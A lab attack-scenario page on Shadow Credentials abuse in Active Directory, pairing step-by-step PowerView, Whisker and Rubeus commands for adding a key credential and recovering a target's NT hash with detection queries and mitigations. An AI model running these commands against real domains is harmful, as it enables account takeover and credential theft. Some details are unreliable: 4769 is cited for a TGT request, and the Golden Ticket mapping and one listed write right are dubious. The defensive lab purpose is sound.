# Attack Scenario: Shadow Credentials (msDS-KeyCredentialLink Abuse)

This scenario demonstrates persistence and privilege escalation by writing an attacker-controlled
key-trust credential (a "shadow credential") into a target principal's `msDS-KeyCredentialLink`
attribute, then authenticating as that principal via PKINIT with no password change and no
certificate from an AD CS server. Any principal with `GenericWrite`, `GenericAll`,
`WriteProperty` on this attribute, or `Validated-MS-DS-Additional-DNS-Host-Name`-style write
rights over the target object can use it — commonly reached via the same ACL misconfigurations
that enable RBCD and are routinely surfaced by BloodHound.

## MITRE ATT&CK Techniques:
- T1556.006 – Modify Authentication Process: Multi-Factor Authentication (Key Trust)
- T1558.001 – Golden Ticket (equivalent impact once the KRBTGT or a DA-equivalent is reached)
- T1098 – Account Manipulation

## Lab Environment
- **Domain Controller:** dc01.internal.lab (Windows Server 2025, PKINIT enabled by default)
- **Target principal:** svc-webapp (service account) or a user/computer object
- **Attacker-controlled principal:** ws01$ or any account with write access to the target's
  `msDS-KeyCredentialLink` attribute
- **Attacker host:** attacker-vm

Preconditions:
- Attacker controls a principal with `GenericWrite`/`GenericAll`/`WriteProperty` over the target
  object (a common outcome of over-permissioned delegated AD administration, flagged by
  BloodHound as a Shadow Credentials edge)
- Domain functional level and DC support PKINIT key-trust (default since Windows Server 2016 DCs;
  no ADCS/certificate services required)

## Objectives
- Identify writable `msDS-KeyCredentialLink` paths with BloodHound
- Add an attacker-generated key pair to the target's `msDS-KeyCredentialLink`
- Request a TGT via PKINIT using the private key, recovering the target's NT hash in the process
- Authenticate as the target principal without ever knowing or changing its password

## Execution
### 1. Find writable key-credential paths
```
Get-DomainObjectAcl -Identity svc-webapp -ResolveGUIDs | ? { $_.ActiveDirectoryRights -match "WriteProperty|GenericWrite|GenericAll" }
```
BloodHound: look for `AddKeyCredentialLink` edges into the target.

### 2. Add a shadow credential (Whisker / pyWhisker)
```
Whisker.exe add /target:svc-webapp
```
This generates a certificate, writes its public key into `msDS-KeyCredentialLink`, and prints a
PFX plus the command to use it.

### 3. Request a TGT via PKINIT and recover the NT hash
```
Rubeus.exe asktgt /user:svc-webapp /certificate:<pfx> /password:<pfx-password> /getcredentials /nowrap
```
`/getcredentials` uses the PAC's `PAC_CREDENTIAL_INFO` (U2U) to recover the account's NT hash —
from here the attacker can pass-the-hash or pass-the-ticket as `svc-webapp` indefinitely.

### 4. Clean up / rotate as needed
```
Whisker.exe remove /target:svc-webapp /deviceid:<guid-printed-in-step-2>
```

## Detection Guidance

### Defender for Identity
- Alert: "Suspicious additions to the msDS-KeyCredentialLink attribute"

### Event Logs
- Event ID 5136 (directory-service object modified) where `AttributeLDAPDisplayName` is
  `msDS-KeyCredentialLink`, from a non-admin or unexpected principal
- Event ID 4769 immediately after, requesting a TGT for the same target principal, with
  `CertificateIssuerName` absent (no ADCS cert chain — PKINIT via raw key trust)

### KQL Example – Sentinel
```
SecurityEvent
| where EventID == 5136
| where AttributeLDAPDisplayName == "msDS-KeyCredentialLink"
| project TimeGenerated, SubjectAccount, ObjectDN, OperationType
| order by TimeGenerated desc
```

## Mitigations
- Audit and tightly scope `GenericWrite`/`GenericAll`/`WriteProperty` delegations on user,
  computer, and gMSA objects — the same hygiene pass that closes RBCD abuse also closes this
- Enable auditing for `msDS-KeyCredentialLink` writes (requires DS object-access auditing with
  attribute-level tracking, SACL on the attribute)
- Alert on 5136 events for this attribute from any principal outside your PKI/identity team
- Where possible, monitor for PKINIT TGT requests with no corresponding AD CS-issued certificate

## References
- https://attack.mitre.org/techniques/T1556/006/
- https://github.com/eladshamir/Whisker
- https://github.com/ShutdownRepo/pywhisker
- https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab

[← Back to Lab Index](../../README.md)
[→ Related: RBCD](./rbcd.md)
